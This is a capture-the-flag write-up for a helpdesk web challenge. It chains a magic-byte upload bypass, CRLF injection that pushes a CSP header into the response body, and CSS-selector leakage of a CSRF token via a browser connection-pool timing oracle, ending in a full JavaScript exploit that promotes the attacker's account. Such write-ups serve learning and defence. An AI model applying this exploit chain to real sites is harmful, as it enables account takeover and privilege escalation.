This challenge is from NiteCTF 2026, authored by @wixter_07. I always appreciate CTFs that run a writeup competition alongside the main event, because you simply can't slop a writeup lol

`Disclaimer`: English isn't my first language, so forgive me for any grammatical errors 😭

<div style="text-align: center;">
  <video src="https://media.tenor.com/GkkSj_sMGQcAAAPo/alexswrld-alexswrid.mp4" width="200" autoplay loop muted playsinline></video>
</div>

Let's do a quick overview first of what the web app does, what features it has, and which ones look interesting.
### Dashboard

![[Pasted image 20261214135854.png]]

### New Ticket Form

![[Pasted image 20261214135938.png]]

### Ticket page

![[Pasted image 20261214140035.png]]

### Settings 

![[Pasted image 20261214141943.png]]

from what u can see It's a pretty small app: the dashboard is really just a list of the tickets you opened. Then a New ticket form, a ticket page, and Settings. 

<div style="text-align: center;">
  <img src="monkey_sniff.gif" width="250">
</div>

Two things felt very sus: the Escalate section on the ticket page, and the Bearer token in Settings. Let's dig into Escalate, because just from the name "escalate" it's already very interesting
### Escalate

![[Pasted image 20261214193550.png]]

![[Pasted image 20261214151155.png]]

Okay, so what the `POST /escalate` route does is pretty simple. It triggers the bot visit, and we can already guess that this URL is where the bot goes. Classic bot-challenge setup.

And one more thing: the hostname has to be exactly `helpdesk.tessera.test` or `files.tessera.test`, so we can't send the bot to our own server.

Okay, so what can we do now? Take a look at the message you get when a URL gets rejected: _"Only links to Tessera tickets or attachments can be escalated."_ Which made me ask: wait, can we upload any file?
### Post tickets

![[Pasted image 20261214195151.png]]

From the `POST /tickets` route there's a message: _"Attachments must be PNG, JPEG, GIF or WebP screenshots."_ The check runs through `sniffImage()`. I'm curious how that function verifies it, so let me dig in
### sniffImage

![[Pasted image 20261214195222.png]]

- `buf.subarray(0, 8).equals(Buffer.from('89504e470d0a1a0a', 'hex'))`, the first 8 bytes are the signature for PNG, so this is the PNG check.
- `buf[0] === 0xff && buf[1] === 0xd8 && buf[2] === 0xff`, the first 3 bytes are the JPEG start marker `FF D8 FF`, so this is the JPEG check.
- `buf.subarray(0, 6).toString('latin1') === 'GIF89a'` or `'GIF87a'`. It is basically the `GIF` identifier, and the bytes after it are just the version (89a for 1989, 87a for 1987). The version does not matter here.
- `buf.subarray(0, 4).toString('latin1') === 'RIFF'` and `buf.subarray(8, 12).toString('latin1') === 'WEBP'`. Same as the ones above, this is the WEBP identifier

Okay, here is what makes `sniffImage` interesting. Like I broke down above, it only checks the identifier. It never parses the whole file.

> [!question]- Why is an identifier-only check dangerous?
>Let's understand briefly what the identifier is for. A simple example is an image viewer, Photoshop or whatever. To show a picture, the viewer needs pixels, but a file like PNG, JPEG, GIF, WebP and so on is not pixels, it is bytes. So it has to be decoded into pixels, and each format lays out those bytes differently, which means the decoding step is different for each one.
>
>And figuring out the type by reading the entire file is slow, especially for big files. That is what the identifier is for: the first few bytes tell the viewer which decoder to use, without reading the whole thing
>
>Okay, we already understand what the identifier is for. Now, when does this become dangerous? Say your app only allows images, PNG, JPEG and so on, but the check only looks at the identifier. And somewhere else the file gets treated based on its extension. Boom the filetype allowlist is bypassed.
>
>Let's do a simple PoC. Say there's a filter that only checks the first bytes, say `GIF89a`. We'll use a Python server, which derives the `Content-Type` from the file extension, and when the browser sees that header in the response, it treats the file as that type
>
>![[Pasted image 20261214215343.png]]
>
>![[Pasted image 20261214220026.png]]
>
>![[Pasted image 20261214220130.png]]
>
>As you can see, both files have the same content: a script that changes document.title. But remember, the Python server reads the extension and sets the response Content-Type from it, and the browser treats the file according to that header.
>
>And you can see it: when we open poc.gif we get Content-Type: image/gif, the browser treats it as a gif, so our JS script does not run. When we open poc.html our JS script runs right away, because it is treated as HTML, and our JS script runs in HTML.

So at this point I just try a simple script with the `GIF89a` identifier. It does not have to be GIF, PNG or JPEG would pass the check the same way, but GIF is the easiest to write by hand since the identifier is plain ASCII.

``` bash
printf 'GIF89a<script>document.title="pwned"</script>' > poc.html

```

![[Pasted image 20261215053607.png]]

![[Pasted image 20261215054022.png]]

Then I got blocked. And this CSP is different from the one in `server.js`. Outside of that, there's no other app file that sets a CSP header. So the only thing I can think of is that it must be the proxy setting that CSP. Let's check our proxy configuration

### Tessera.conf

![[Pasted image 20261215054853.png]]

Okay, so the CSP that blocked us really did come from the proxy. And the way it is written makes it very bypassable.

Before we go further, let's recall how that path is built on the upload side

![[Pasted image 20261215060123.png]]

`fid` is 32 hex, which is exactly what `[a-f0-9]{32}` expects. The second segment is just the original filename, percent-encoded. And that second segment is what the regex captures as `$fname`

What makes this bypassable is exactly that: `$fname` is placed straight into the header value. An HTTP response is headers followed by a body. Headers are just lines ending in `\r\n`, and the header block ends with one extra empty line, so the boundary between headers and body is `\r\n\r\n` (basically CRLF injection).

Because the `fname` value goes straight into the `Content-Disposition` header, if we make our filename contain `\r\n\r\n`, everything below it becomes body, since, as mentioned earlier, `\r\n\r\n` is the separator between headers and body. And because the CSP header sits below `Content-Disposition`, it goes into the body too. CSP only works as a header, so once it is in the body, it is no longer active, and the sandbox is gone.

![[Pasted image 20261215083205.png]]

Okay, so now we know how to bypass the CSP with CRLF. But how do we actually upload the file? We can't just put `\r\n\r\n` in the filename: Windows doesn't even allow a backslash in a file name.

![[Pasted image 20261215084105.png]]

Luckily, the uploaded file is written to disk based only on fid. The filename we upload is not used at all.

![[Pasted image 20261215084139.png]]

And when we want to read it, that request is served by nginx, and it goes by `fid` only too: `alias /srv/files/$fid`

So we can conclude that the filename does not matter at all for deciding which file gets read. After we upload it, we can change the filename part of the URL to anything we want, as long as the `fid` stays the same, even the extension.

And how does nginx recognise the extension? Same reason as the Python server: it has a table of what `.html`, `.png` and so on map to, returns the matching `Content-Type`, and the browser follows that header to treat the file as that type.

![[Pasted image 20261215092751.png]]

Let's do a PoC. We upload a file named `poc.gif` with this content:

``` bash
printf 'GIF89a<script>document.title="pwned"</script>' > poc.gif
```

![[Pasted image 20261215094137.png]]

From the `poc.gif` we uploaded, this is the starting state: opening it directly treats it as a gif

![[Pasted image 20261215094041.png]]

Proof that the filename and extension can be anything we want: as long as the `fid` is the same, it refers to the same file, and the extension decides what it's treated as.

![[Pasted image 20261215094723.png]]

Now, when we put a CRLF in the filename, the console error is gone. That means the CSP is bypassed. But the script still doesn't execute.

![[Pasted image 20261215095545.png]]

So what happens? The answer is in the HTTP response. The CSP is now in the body, but `Content-Length` is still 45, which is the file size. `Content-Length` tells the browser how many bytes of body to read, and since the headers are now part of the body, our script sits below them and never gets read. The first 45 bytes are all filled with header text now.

What trick can we use? It is pretty simple: pad the malicious file with junk. The file size gets bigger, so `Content-Length` increases too. We put the junk after the script, so even though the browser still can't read the whole file, because the headers are now part of the body, that's fine. We only need it to read as far as the end of our script. The junk is only there to increase `Content-Length`, it isn't meant to be read.

``` bash 
{ printf 'GIF89a<script>document.title="pwned"</script>'; printf '%01000d'; } > poc.gif
```

![[Pasted image 20261215101548.png]]

To add the junk, we can just use `printf '%01000d'`. It just prints 1000 zeros, and those zeros are our junk to bump `Content-Length`.

![[Pasted image 20261215102053.png]]

And yes, we got our script running. You can see the title changed to `pwned`

Okay, we have an XSS now. But where can we actually get the flag from? Maybe we can use the XSS to make the bot grab it and hand it over to us.

![[Pasted image 20261215105757.png]]

Okay, so we can get the flag if we request `/staff/vault`, and it comes back in the response. There are some constraints here: `default-src 'none'` and `frame-ancestors 'none'`.

So from our XSS in the bot's browser, we cannot load /staff/vault in an iframe and send the result to our server, because of SOP and frame-ancestors. The XSS runs on port 8081, while the app is on port 80, so that is a different origin. We also can't make the bot fetch it directly and send the result to us, again because of SOP.

So given those constraints, my guess is that we have to change our own role to `agent`. Why? Because it looks off: the vault is the kind of route you'd expect to be locked down to just `admin`, but `agent` is allowed too. That looks intentional, like it exists for us to escalate into.

![[Pasted image 20261215113323.png]]

Okay, our initial guess was right: there is a route that escalates the role, and it really does go to `agent`.

![[Pasted image 20261215115401.png]]


So all we have to do is make the bot send the POST to `/staff/members` with our username, and our role becomes `agent`.

But there is one problem. Looking at the code above, there is a CSRF check on every POST request, so we have to find a way to leak the token.

![[Pasted image 20261215115721.png]]

And luckily, the CSRF token is only generated once per session, which makes it easier for us to leak compared to a new token on every request.

### CSS Injection 

After spending some time thinking about how to leak the CSRF token, I looked around the app and noticed the CSRF token lives in an attribute

![[Pasted image 20261215190253.png]]

My intuition was that we can leak it using CSS injection, because CSS selectors can match attributes. As we can see in the screenshot above, the CSRF token is the value of the `content` attribute of a `<meta>` tag, so it sits in something CSS can match on.

For example, `meta[name="csrf-token"][content^="2"]` asks whether the token starts with 2

So because of that, CSS injection is worth a try, and I'm looking for where we can get our CSS loaded on the page

![[Pasted image 20261215192746.png]]

![[Pasted image 20261215193030.png]]

Looking at the `GET /theme.css` route, it serves CSS, and we can put our own custom CSS in, because it pulls the theme from `themeOf(res.locals.user)`, which reads `u.theme` (the user's own theme) and only falls back to `DEFAULT_THEME` if it is not set.

And one more thing to look at: that theme gets sent as the response through `views.themeCss`. Let's see what that does.

![[Pasted image 20261215200920.png]]

Okay, so this is where our custom CSS lands. The interesting part: if we could insert a `}` into it, we could break out. So let's see whether there is any validation when we upload our CSS.

> [!note]- What a breakout would change
> Say we inject into `t.primary`. The template is:
>
> ```css
> .topbar { background-color: ${t.primary} }
> ```
>
> Without a breakout, we only get one rule out of that value.
>
> ```css
> t.primary = 'red; :root:has(meta[name="csrf-token"][content^="6"]) & { ... }'
> ```
>
> ```css
> .topbar { background-color: red; :root:has(meta[name="csrf-token"][content^="6"]) & { ... } }
> ```
>
> With a breakout, the first thing we put in is a `}`.
>
> ```css
> t.primary = 'red; } ...'
> ```
>
> That closes the `.topbar` rule:
>
> ```css
> .topbar { background-color: red; } ...
> ```
>
> We are out of the template's `.topbar` block now, so we can write rules freely and as many as we want, not just the one the template gives us.
>
> ```css
> t.primary = 'red; } :root:has(meta[name="csrf-token"][content^="60"]) .topbar { ... } :root:has(meta[name="csrf-token"][content^="61"]) .topbar { ... }'
> ```
>
> ```css
> .topbar { background-color: red; } :root:has(meta[name="csrf-token"][content^="60"]) .topbar { ... } :root:has(meta[name="csrf-token"][content^="61"]) .topbar { ... }
> ```

![[Pasted image 20261215192248.png]]

![[Pasted image 20261215192422.png]]

![[Pasted image 20261215192513.png]]

So nice try, lol. Turns out the values we put in the keys get checked: no `}`, and not even `\`, which we could have used to write `\7D` for `}`. So our breakout trick to make the leak easier fails. Okay, that's fine, we can still leak, it's just harder

Now the important part of CSS injection is the oracle: how do we know whether the condition is true or false? We can't just point background-image at our own server, because the CSP has img-src 'self', so it has to be same-origin.

![[Pasted image 20261215221308.png]]

![[Pasted image 20261215222814.png]]

Found the oracle. First we need to know one Chrome behaviour: it only opens up to 6 connections to the same origin at once.

I know this because I've hit it before, in a CTF where I had to leak a nonce. Back then I held the responses and fired a bunch of requests at once, so the limit of 6 was reached and the rest were queued behind the first six.

Without holding the responses, this would not happen. Normally the server answers quickly, the socket goes back to the pool right away, and you never see the limit. It depends on the case, though: the server could also just be slow, and then the six slots stay busy for a while. Either way, the point is that the slots have to stay busy long enough to trigger this Chrome behaviour.

Which is why `/api/live/poll` fits: we can set a `timeout`, and the request stays pending for that long instead of finishing immediately.

So for our oracle, on a true guess we fire a lot of requests, they use up all six slots and the rest have to wait, so the request takes long. On a false guess, nothing is filling the slots, so it finishes fast.

### Monitoring the oracle

So we already have the oracle: on a true guess we fire a bunch of requests to hit the Chrome behaviour so the response takes long, on a false guess it comes back fast.

We can use the same trick to monitor each round of the CSS injection. Suppose we guess the token starts with `8`: once the CSS is loaded, our XSS fires a request. Before firing it, we note the time with `performance.now()`, which is milliseconds since this page started loading. When the request finishes, we subtract the two.

``` js  
const t0 = performance.now();  
await fetch('http://helpdesk.tessera.test/static/style.css ', { mode: 'no-cors' });  
const dt = performance.now() - t0;

const match = dt > L;
```

> [!note]- What `L` is
> After subtracting the two `performance.now()` values we have `dt`, but we still need to know how big `dt` has to be to count as a match.
>
> That is what `L` is for. Before exploiting, we calibrate first with one case we already know is true and one we know is false.
>
> True case, `content^=""` is always true because every string starts with the empty string:
>
> ```css
> red; :root:has(meta[name="csrf-token"][content^=""]) & { background-image: url(/api/live/poll?timeout=300&h=0), url(/api/live/poll?timeout=300&h=1), ... }
> ```
>
> False case, `content^=" "` is always false because the token is hex, so it never starts with a space:
>
> ```css
> red; :root:has(meta[name="csrf-token"][content^=" "]) & { background-image: url(/api/live/poll?timeout=300&h=0), url(/api/live/poll?timeout=300&h=1), ... }
> ```
>
> Measuring both gives us roughly what a true and a false look like:
>
> ```
> whenFalse ≈ 4ms
> whenTrue  ≈ 325ms
> L = (whenFalse + whenTrue) / 2
> ```
>
> We do not need the full `whenTrue` to count as a match, since latency varies anyway. The midpoint is enough because the false case never gets near it, and it also covers the case where `whenTrue` comes back faster than it did during calibration.

> [!note]- Why `fetch('/static/style.css')`
> We do not have to hit `/static/style.css` in particular. All we need is a request to the same origin as the oracle, so it ends up in the same connection pool. If the guess is false our fetch comes back fast, if the guess is true it comes back slow, and that is what we measure.
>
> ```js
> await fetch('http://helpdesk.tessera.test/static/style.css', { mode: 'no-cors' });
> ```
### Updating our CSS

![[Pasted image 20261216053327.png]]

![[Pasted image 20261216053839.png]]

![[Pasted image 20261216054133.png]]

So after we have the oracle, to monitor it we need a way to update our CSS ruleset each round. We cannot ask the bot to POST the theme, because of course that needs a CSRF token. Luckily the author gave us a place to update it: `PUT /api/v1/theme`, which takes an API token and writes the theme for the user that token belongs to. And we already have that from the start, since `/settings` gives us an API token.

That route also solves the cross-origin problem: the XSS page is on`:8081`, and the app on`:80`, and `/api/v1` is the only router that runs `api.use(cors())`. That means it sets `Access-Control-Allow-Origin: *`. So the bot can use our own token to update our theme.

### Search Optimization 

Remember that we can only post one rule per theme value, because we cannot escape with `}`. The CSRF token is 32 hex characters, and asking about one character at a time would be 16 guesses per character, over 500 requests, which would never fit in the bot's window. 

![[Pasted image 20261216060524.png]]

So we use binary search. If you don't know binary search, learn it now, it is very useful for this kind of optimisation: [Binary Search - GeeksforGeeks](https://www.geeksforgeeks.org/dsa/binary-search/ "https://www.geeksforgeeks.org/dsa/binary-search/").

Let's take the first character. It is one of 16 hex values, so we split them in half and ask about one half. We can do that inside a single `:has(...)` by listing all the candidates:

``` css  
:root:has(  
meta[name="csrf-token"][content^="0"],  
meta[name="csrf-token"][content^="1"],  
meta[name="csrf-token"][content^="2"],  
meta[name="csrf-token"][content^="3"],  
meta[name="csrf-token"][content^="4"],  
meta[name="csrf-token"][content^="5"],  
meta[name="csrf-token"][content^="6"],  
meta[name="csrf-token"][content^="7"]  
) & { background-image: url(/api/live/poll?timeout=300&h=0), ... }
```

Say it comes back false, so the first character is not in 0-7, it has to be in 8-f.

From 8-f the two halves are 8-b and c-f, so the next round asks about 8-b. Suppose that comes back true; then it is in 8-b.

The halves of 8-b are 8-9 and a-b, so we ask about 8-9. Suppose that comes back true too, then it is in 8-9.

The last split is just 8 and 9, so we ask about 8. Suppose that comes back false, then the first character is `9`.

16 → 8 → 4 → 2 → 1, so 4 requests per character.

Then we do the same for the second character, with the prefix fixed to `9`:

``` css  
:root:has(  
meta[name="csrf-token"][content^="90"],  
meta[name="csrf-token"][content^="91"],  
meta[name="csrf-token"][content^="92"],  
meta[name="csrf-token"][content^="93"],  
meta[name="csrf-token"][content^="94"],  
meta[name="csrf-token"][content^="95"],  
meta[name="csrf-token"][content^="96"],  
meta[name="csrf-token"][content^="97"]  
) & { ... }
```

And so on for the rest of the token. 4 × 32 = 128 requests

Note that this only works because our oracle gives us a boolean, true or false.

### Shadowing `/theme.css` with our own session

![[Pasted image 20261216063405.png]]

![[Pasted image 20261216063514.png]]

Now the last problem: the admin cannot post their own theme, so we have to post it with our own account. But how does the admin load our CSS, when `GET /theme.css` renders `themeOf(res.locals.user)` and `res.locals.user` is just whoever the session belongs to?

The trick is cookie shadowing. We only need our session for the `/theme.css` request itself; everything else has to stay on the admin's session, because the CSRF token and `POST /staff/members` come from it. So we set our cookie on that exact path only:

``` js  
document.cookie = 'tessera_sid=<our sid>; path=/theme.css';
```

### Putting it all together - Exploit




#### Palod.html

``` html
GIF89a
<script>
(async () => {
  const app = 'http://helpdesk.tessera.test';
  const sid = 'PASTE_SID', apiToken = 'PASTE_TOKEN', username = 'PASTE_USERNAME';
  const sleep = ms => new Promise(r => setTimeout(r, ms));
  const hex = '0123456789abcdef';
  const pollTimeout = 300, reopenAfter = 2500, budget = 72000;
  let threshold, minWait;   // set by calibration
  const start = Date.now();

  // cookies ignore ports: this shadows the admin session for /theme.css only
  document.cookie = 'tessera_sid=' + sid + '; path=/theme.css';

  let progress = 'boot', pollSeq = 0, seq = 0, popup, popupBorn;

  // primary is the question, accent is the progress we report
  const setTheme = primary => fetch(`${app}/api/v1/theme`, {
    method: 'PUT',
    headers: { 'content-type': 'application/json', authorization: 'Bearer ' + apiToken },
    body: JSON.stringify({ primary, accent: progress }),
  });

  // nine polls behind a :has() condition
  const rule = sel => {
    const n = ++pollSeq;
    const polls = Array.from({ length: 9 },
      (_, i) => `url(/api/live/poll?timeout=${pollTimeout}&h=${i}&n=${n})`);
    return `red; :root:has(${sel}) & { background-image: ${polls.join(',')}`;
  };
  const metas = ps => ps.map(p => `meta[name="csrf-token"][content^="${p}"]`).join(',');

  // time one request to the app origin
  const probe = async () => {
    const t0 = performance.now();
    try { await fetch(`${app}/static/style.css?p=${Math.random()}`, { credentials: 'include', mode: 'no-cors' }); } catch (e) {}
    return performance.now() - t0;
  };

  // the bot closes popups after 3s
  const openPage = async () => {
    const url = `${app}/n?r=${++seq}`;
    if (popup && !popup.closed && performance.now() - popupBorn <= reopenAfter) {
      popup.location = url;
      await sleep(25);
    } else {
      try { if (popup && !popup.closed) popup.close(); } catch (e) {}
      popup = window.open(url, 'pw' + seq);
      popupBorn = performance.now();
      await sleep(40);
    }
  };

  const median = a => a.slice().sort((x, y) => x - y)[a.length >> 1];

  // wait until a probe is slow; returns how long it took, or null on timeout
  // false is detected early after minPolls probes and minWaitMs
  const waitForSlow = async (maxWait, minPolls = Infinity, minWaitMs = Infinity) => {
    const t0 = performance.now();
    let n = 0;
    while (performance.now() - t0 < maxWait) {
      if (await probe() >= threshold) return performance.now() - t0;
      if (++n >= minPolls && performance.now() - t0 >= minWaitMs) return null;
    }
    return null;
  };

  // is this selector true? a slow probe means yes
  const ask = async sel => {
    await setTheme(rule(sel));
    await openPage();
    return await waitForSlow(1600, 4, minWait) !== null;
  };

  popup = window.open(`${app}/n?r=0`, 'pw0');
  popupBorn = performance.now();
  await sleep(400);

  // calibration false: a prefix that can never match, the pool stays empty
  await setTheme(rule(metas([' '])));
  await openPage();
  const idles = [];
  for (let i = 0; i < 6; i++) idles.push(await probe());
  const idle = median(idles);
  threshold = Math.min(240, Math.max(140, Math.round(idle * 1.8)));

  // calibration true: the empty prefix matches every token, the pool fills up
  const trueSamples = [];
  for (let i = 0; i < 3; i++) {
    await setTheme(rule(metas([''])));
    await openPage();
    trueSamples.push(await waitForSlow(1800));
    await setTheme('red');
    await openPage();
    await sleep(pollTimeout + 120);
  }
  const okTrue = trueSamples.filter(v => v !== null);
  const calFailed = okTrue.length < 2;
  const trueMedian = okTrue.length ? median(okTrue) : 0;
  minWait = Math.min(600, Math.max(360, Math.round(Math.max(0, ...okTrue) + 100)));
  progress = (calFailed ? 'cal failed: ' : '') +
    `cal idle=${Math.round(idle)} true=${Math.round(trueMedian)} threshold=${threshold} wait=${minWait}`;
  await setTheme('red');
  if (calFailed) return;

  // binary search the admin csrf token: 32 chars, 4 rounds each
  let csrf = '';
  while (csrf.length < 32 && Date.now() - start < budget) {
    let lo = 0;
    for (let bit = 3; bit >= 0; bit--) {
      const half = 1 << bit;
      const prefixes = Array.from({ length: half }, (_, k) => csrf + hex[lo + k]);
      if (!await ask(metas(prefixes))) lo += half;   // false: other half
    }
    csrf += hex[lo];
    progress = `token=${csrf}`;
  }

  // promote ourselves to agent
  if (csrf.length === 32) await fetch(`${app}/staff/members`, {
    method: 'POST', credentials: 'include', mode: 'no-cors',
    headers: { 'content-type': 'application/x-www-form-urlencoded' },
    body: `username=${encodeURIComponent(username)}&role=agent&_csrf=${csrf}`,
  }).catch(() => {});

  progress = csrf.length === 32 ? `done:${csrf}` : `timeout:${csrf}`;
  await setTheme('red');
})();
</script>
<!-- padding, only to increase Content-Length so the leaked header text does not eat the script -->
<!--PPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPP-->
```